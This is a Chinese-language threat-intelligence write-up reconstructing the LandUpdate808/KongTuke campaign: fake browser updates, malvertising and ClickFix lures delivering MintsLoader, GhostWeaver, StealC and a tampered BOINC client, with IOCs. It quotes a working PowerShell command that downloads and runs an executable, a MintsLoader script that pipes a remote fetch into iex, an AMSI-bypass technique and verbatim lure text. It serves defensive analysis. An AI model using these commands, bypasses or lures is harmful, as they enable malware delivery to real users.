# [事件] LandUpdate808 借被黑站点假更新与 ClickFix 投递前置载荷

* **攻击类型**：被黑站点网页注入（Web Inject）与恶意搜索广告双通道社工诱骗（结合“假浏览器更新 / FakeUpdates”与“假 Cloudflare ClickFix『Fix It』按键粘贴执行 PowerShell”，经多阶段加载器 `MintsLoader` 投递 `GhostWeaver` RAT、`StealC` 窃密木马及恶意篡改版 `BOINC` 客户端）
* **活跃时间与地区**：2024 年 2 月（Insikt Group 溯源最早活动）及 2024 年 7–10 月大规模分发、2024 年 12 月（Malwarebytes 披露跨品牌 `Fix It` ClickFix 活动）、2025 年初至 2025 年 4 月（PEC 认证邮箱与能量/法律行业钓鱼波次）、至 2026 年 6 月（Proofpoint 披露 Operation Endgame 打击同生态 `TA569` 并追踪 `LandUpdate808` 等网页注入集群持续活跃） · 主要波及北美与欧洲（针对工业、石油天然气、能源、法律与专业服务机构，含意大利 PEC 发票钓鱼波次） · Insikt Group 通过恶意软件猎捕共识别 `141` 个 `MintsLoader` 第一阶段 JS 样本与 20 余个活动 ID（`campaign ID`）；同生态网页注入集群每月合计利用数千个被入侵站点（其中 `TA569` 于 2026 年 6 月 18 日 Operation Endgame 行动中被清理 `14,971` 个被黑站点并查封超 `100` 台服务器/域名）
* **涉事软件与样本**：
  * **威胁集群与多阶段加载器**：`LandUpdate808`（又名 `KongTuke` / `TAG-124`）；协同投放多阶段加载器 `MintsLoader`（因特征 URL 参数 `s=mints[NUMBER]` 得名）；同生态并列追踪家族包括 `TA569`（`SocGholish`）、`ClearFake`、`ZPHP`、`ErrTraffic`、`GeoTDS`、`tdsshop`。
  * **后续落地载荷与样本哈希**：
    * `GhostWeaver` PowerShell RAT（Mandiant 追踪为 `UNC4108`，因共用相似自签名 X.509 证书特性曾被误归因至 `AsyncRAT`；Recorded Future 引用样本 SHA-256：`fb0238b388d9448a6b36aca4e6a9e4fbcbac3afc239cb70251778d40351b5765`）
    * `StealC` 信息窃取木马、隐蔽篡改版 `BOINC` 分布式计算客户端（连向恶意 C2 而非标准 BOINC 服务器）
  * **仿冒品牌与钓鱼/投放域名（Malwarebytes 2024-12 披露）**：
    * Google 恶意广告域名：`notefusion.sitemites.com`
    * 仿冒知名软件与服务落地页（Notepad++、Microsoft Teams、FileZilla、UltraViewer、CutePDF、Advanced IP Scanner 等）：`notepad-plus-plus.bonuscos[.]com`、`microsoft.team-chaats[.]com`、`cute-pdf[.]com`、`ultra-viewer[.]com`、`globalnetprotect[.]com`、`sunsetsailcruises[.]com`、`jam-softwere[.]com`、`advanceipscaner[.]com`、`filezila-project[.]com`、`vape-wholesale-usa[.]com`
  * **载荷下载 URL、代理 IP 与 C2 基础设施**：
    * 关联 `#KongTuke` 与 ClickFix 的共享载荷域及 URL：`hxxp[://]topsportracing[.]com/wpnot21`、`hxxp[://]topsportracing[.]com/wp-s2`、`hxxp[://]topsportracing[.]com/wp-s3`、`hxxp[://]topsportracing[.]com/wp-25`、`hxxp[://]chessive[.]com/10[.]exe`、`hxxp[://]212[.]34[.]130[.]110/1[.]e`
    * 其余 `TAG-124` / `MintsLoader` 相关域名与样本：`http://gibuzuy37v2v[.]top/1.php?s=mints13`、`sesraw[.]com`、`Fattura########.js`（意大利语“发票”附件）、反分析失败诱饵响应域 `temp[.]sh`
    * C2 隧道与防弹托管 ASN：`peter-secrets-diana-yukon[.]trycloudflare[.]com`（滥用 Cloudflare Tunnel）、Cloudflare 代理前置 IP `185.106.94[.]190`、`89.31.143[.]90`、`94.156.177[.]6`、`141.8.192[.]93`；后端托管迁往 `BLNWX`、`Stark Industries Solutions Ltd`（`AS44477`）、`GWY IT Pty Ltd`（`AS199959`）及 `SCALAXY-AS`（`AS58061`，旗下 `3NT Solutions LLP` 与 `IROKO Networks Corporation` 属俄语防弹托管商 `Inferno Solutions` / `inferno[.]name`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：被黑网站注入、PEC 发票钓鱼与 Google 恶意广告触达

* **行为序列与强迫交互**：
  1. **路径 A（被黑站点 `FakeUpdates` / `KongTuke` 注入）**：`LandUpdate808`（`KongTuke` / `TAG-124`）及同类网页注入团伙通过弱口令爆破、未修补 CMS 插件/主题或残留 PHP 后门入侵海量合法企业与资讯网站，植入恶意 JavaScript（如假更新脚本 `update.js`）并建立隐藏持久化插件。当普通访客浏览正常网页并通过地理与浏览器环境筛查后，页面内容被直接覆写为“浏览器需要更新”或“请点击验证”弹窗。
  2. **路径 B（Google 搜索恶意广告引流，2024 年 12 月实证）**：用户在 Google 搜索常见软件（如 `'notepad'`）时，顶部赞助广告位出现攻击者投放的恶意广告（`notefusion.sitemites.com`），诱使受害者点击进入高仿品牌官网下载页。
  3. **路径 C（定向邮箱与意大利 PEC 认证邮件钓鱼，2024 年末–2025 年初）**：攻击者向北美与欧洲能源、油气及法律行业发送含恶意 JavaScript 附件（如伪装发票 `Fattura########.js`）或 ClickFix 验证页链接的钓鱼邮件，其中针对欧洲的波次特意借道意大利 PEC（认证电子邮件）系统发送以伪造官方可信度。

![阶段 1 实景（报告原图）：Google 搜索 notepad 时顶部展示的 Sponsored 恶意广告 notefusion.sitemites.com](../assets/report_screenshots/p4_cf/www-malwarebytes-com-8843ea70a7_96c2ecef.png)

* **真实诱骗原话 / 界面文案**：

> **【Google 恶意赞助广告引流文案（Malwarebytes 实景截图核验）】**
> * `"notefusion.sitemites.com — Digital note-taking — Enhance your Note-taking skills. Organize your Notes effectively."`（直译：数字笔记——提升您的笔记技能，高效整理您的笔记。）

#### 阶段 2：高仿官方下载页诱骗或“伪浏览器更新”弹窗引导

* **行为序列与强迫交互**：
  1. **高仿官网诱导点击下载**：通过恶意广告或定向链接进入仿冒站点（例如高仿 Notepad++ 官网 `notepad-plus-plus.bonuscos[.]com/downloadno...`、伪装 `Current Version 8.7.2` 与绿色 `DOWNLOAD` 按钮，以及仿冒 Microsoft Teams、FileZilla、UltraViewer、CutePDF、Advanced IP Scanner 等页面）后，受害者点击 `"DOWNLOAD"` 按钮，却并非直接获得安装包，而是被重定向至下一级恶意验证页（如 `/downloadnotepad/additional-check.html`）。
  2. **被黑站点假更新劫持**：在被入侵的合法网站上，访客触发注入脚本后屏幕弹出仿冒浏览器官方安全更新界面，诱导下载并运行名为更新包的恶意 JavaScript 载荷（一阶段 `MintsLoader`）。

![阶段 2 实景（报告原图）：仿冒 Notepad++ v8.7.2 官网的恶意下载页 notepad-plus-plus.bonuscos.com/downloadno...](../assets/report_screenshots/p4_cf/www-malwarebytes-com-8843ea70a7_69b8a367.png)

* **真实诱骗原话 / 界面文案**：

> **【高仿 Notepad++ 下载页界面文案（Malwarebytes 实景截图核验）】**
> * `"Download Notepad++ x64"` / `"Current Version 8.7.2"` / `"DOWNLOAD"`（直译：下载 Notepad++ x64 / 当前版本 8.7.2 / 下载）
>
> **【原文转述话术】**
> * 在被黑站点驱动的假更新链中，页面伪装成用户正在使用的浏览器或系统官方弹窗通知，提示浏览器或软件需要更新，诱导访客点击下载并运行伪装脚本。

#### 阶段 3：假 Cloudflare ClickFix 页面诱骗按键粘贴并隐藏执行 PowerShell

* **行为序列与强迫交互**：
  1. **伪造 Cloudflare 安全校验与文档离线显示故障**：重定向落地页（如 `notepad-plus-plus.bonuscos.com/downloadnotepad/additional-check.html`）套用 Cloudflare 橙色云图标与品牌介绍文字，声称需要验证访客是否为人类或解决文档显示异常。
  2. **“Fix It”按钮静默写入剪贴板并诱导 `Win + R` → `Ctrl + V` → `Enter`**：界面提供 `"Fix It"` 与 `"Retry"` 按钮。受害者一旦点击 `"Fix It"`，网页脚本即将一段经过隐藏窗口参数封装的 PowerShell 下载执行命令静默写入系统剪贴板；页面随后以图文指令引导用户在键盘依次按下 `Win + R` 打开“运行”对话框、按 `CTRL + V` 粘贴命令并按 `Enter` 回车执行。
  3. **跳转真官网掩人耳目**：在 Malwarebytes 捕获的剪贴板指令末尾，命令在下载执行 `c:\users\public\10.exe` 的同时还会启动浏览器打开真正的 `https://notepad-plus-plus.org/downloads/`，令受害者误以为验证已通过并顺利进入官方下载页，从而毫无察觉后台已被植入木马。

![阶段 3 实景（报告原图）：伪装 Cloudflare 的 ClickFix 页面引导点击 Fix It 并按 Win+R、CTRL+V、Enter 执行剪贴板中 PowerShell 下载命令](../assets/report_screenshots/p4_cf/www-malwarebytes-com-8843ea70a7_d0459551.png)

* **真实诱骗原话 / 界面文案**：

> **【伪装 Cloudflare ClickFix 校验框全量原话（Malwarebytes 正文与实景截图核验）】**
> * `"verify you are human by completing the action below"`（直译：请完成以下操作以验证您是真人）
> * `"Your browser does not support correct offline display of this document. Please follow the instructions below using the “Fix it” button"`（直译：您的浏览器不支持正确离线显示此文档。请使用“Fix it”按钮按照以下说明操作）
> * `"Cloudflare is built on an intelligent, secure, high-speed global network. We help businesses regain control of their technology and security environments by reducing complexity and improving visibility across their on-premises, public cloud, SaaS and public Internet domains."`（直译：Cloudflare 构建于智能、安全、高速的全球网络之上，帮助企业重掌技术与安全环境控制权……）
> * `"Press the key combination Win + R and then CTRL + V, then press Enter."`（直译：请按下组合键 Win + R，接着按 CTRL + V，然后按 Enter。）
> * `"notepad-plus-plus.org needs to review the security of your connection before proceeding."`（直译：在继续之前，notepad-plus-plus.org 需要审查您连接的安全性。）
> * 按钮标签：`"Fix It"`（立即修复）/ `"Retry"`（重试）

#### 阶段 4：多阶段 `MintsLoader` 反沙箱核验、DGA 寻址与最终窃密/远控载荷部署

* **行为序列与强迫交互**：
  1. **分支 A（ClickFix 链直接拉取并外传指纹）**：隐藏窗口启动的 PowerShell 从关联 `#KongTuke` 的 `topsportracing[.]com/wpnot21` 下载 `10.exe` 至 `C:\Users\Public\10.exe`（并在沙箱运行于 `AppData\Local\Temp\10.exe`），随后立即派生 `systeminfo.exe` 与 `cmd.exe /c "wmic computersystem get manufacturer"` 采集主机指纹，并将信息回传至滥用 Cloudflare Tunnel 的 C2（`peter-secrets-diana-yukon[.]trycloudflare[.]com`）。
  2. **分支 B（`MintsLoader` 一阶段 JS → 二阶段 PowerShell 反沙箱）**：由假更新或 ClickFix/PEC 附件触发的 `MintsLoader` 一阶段混淆 JS 通过 `curl -useb http://[domain]/1.php?s=[campaign]` 拉取二阶段 PowerShell；二阶段在 Base64/XOR 解码后立即修改 `System.Management.Automation.AmsiUtils` 的 `amsiInitFailed` 为 `$true` 瘫痪 AMSI 检测，并依次执行三项系统环境检测（`$isVirtualMachine` 虚拟机判断、`Win32_VideoController.AdapterDACType` 显卡 DAC 标识、`Win32_CacheMemory.Purpose` 一级缓存用途），将三项结果累加进整型 URL 参数 `key` 发往基于当日日期生成的 DGA 域名（路径 `htr.php` 或历史 `2.php`）。
  3. **按环境校验结果投放最终载荷或诱饵**：C2 校验 `key` 参数值——若判定处于沙箱/虚拟机则下发指向 `temp[.]sh` 的诱饵可执行文件混淆视听；若确认为真实物理终端，则下发 `GhostWeaver` PowerShell RAT（使用嵌入脚本的自签名 X.509 证书建立 TLS 客户端认证信道，支持 `sendPlugin` 指令扩展载荷）、`StealC` 窃密木马或经恶意改造、连向攻击者 C2 的隐蔽 `BOINC` 客户端，为后续勒索软件接入提供持久化立足点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Malwarebytes 实景捕获的 ClickFix 剪贴板恶意命令行（`notepad-plus-plus.bonuscos.com`）**：

```powershell
cmd /c start /min powershell -NoProfile -WindowStyle Hidden -Command "$path='c:\users\public\10.exe';iwr http://topsportracing.com/wpnot21 -outfile $path; start-process $path; start-process 'https://notepad-plus-plus.org/downloads/';"
```

* **落地载荷主机指纹采集进程链（Malwarebytes 沙箱实测）**：

```text
C:\Users\Admin\AppData\Local\Temp\10.exe
    C:\Windows\SYSTEM32\systeminfo.exe
        C:\Windows\system32\cmd.exe
            C:\Windows\system32\cmd.exe /c "wmic computersystem get manufacturer"
```

* **`MintsLoader` 一阶段 Base64 变体（`mints13` 活动）解码后的 PowerShell 落地与自删除脚本（Recorded Future 实证）**：

```powershell
$ErrorActionPreference = "Continue"
$randomNamePart1 = -join ((48..57) + (97..122) | Get-Random -Count 5 | % { [char]$_ });
...
$randomNamePart2 = -join ((65..90) + (97..122) | Get-Random -Count 12 | % { [char]$_ });
$scriptToExecute = @"
$ErrorActionPreference = "Continue"
curl -useb "http://gibuzuy37v2v[.]top/1.php?s=mints13" | iex;
Remove-Item "C:\Users\Public\Documents\$($randomNamePart2).ps1" -Force
"@;
"powershell -noprofile -executionpolicy bypass -WindowStyle hidden -c $($scriptToExecute)" | Out-File -FilePath "C:\Users\Public\Documents\$($randomNamePart2).ps1";
powershell -noprofile -executionpolicy bypass -WindowStyle hidden -File "C:\Users\Public\Documents\$($randomNamePart2).ps1";
Remove-Item "$env:APPDATA\*.ps1" -Force
Remove-Item "$env:APPDATA\*.bat" -Force
```

* **`MintsLoader` 二阶段 AMSI 绕过与三阶环境校验计分机制（Recorded Future 实证）**：
  * 通过将 `System.Management.Automation.AmsiUtils` 对象的 `amsiInitFailed` 字段置为 `TRUE` 禁用脚本内容扫描。
  * 三项硬件与虚拟化特征查询（`$isVirtualMachine`、`Win32_VideoController.AdapterDACType` 返回 `"Internal"` / `"Integrated RAMDAC"`、`Win32_CacheMemory.Purpose` 返回 `"L1 Cache"`）分别通过样本专属的布尔表达式与常数值累加至 `key` 变量（例如例示样本中非虚拟化/预期条件下分别累加 `83670406277`、`14467965888`、`27424330481`，异常时累加 `15310805757`），随每日日期种子生成的 DGA 请求 `http://<DGA_DOMAIN>/htr.php?id=<HOSTNAME>&s=<CAMPAIGN_ID>&key=<KEY>` 上报服务端甄别真伪环境。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * ['Fix It' social-engineering scheme impersonates several brands - Malwarebytes](https://www.malwarebytes.com/blog/threat-intel/2024/12/fix-it-social-engineering-scheme-impersonates-several-brands)
  * [Sayonara, SocGholish: Operation Endgame Disrupts Major Cybercrime Operation - Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/sayonara-socgholish-operation-endgame-disrupts-major-cybercrime-operation)
  * [MintsLoader Malware Analysis (TAG-124 / LandUpdate808) - Recorded Future](https://www.recordedfuture.com/jp/research/uncovering-mintsloader-with-recorded-future-malware-intelligence-hunting)
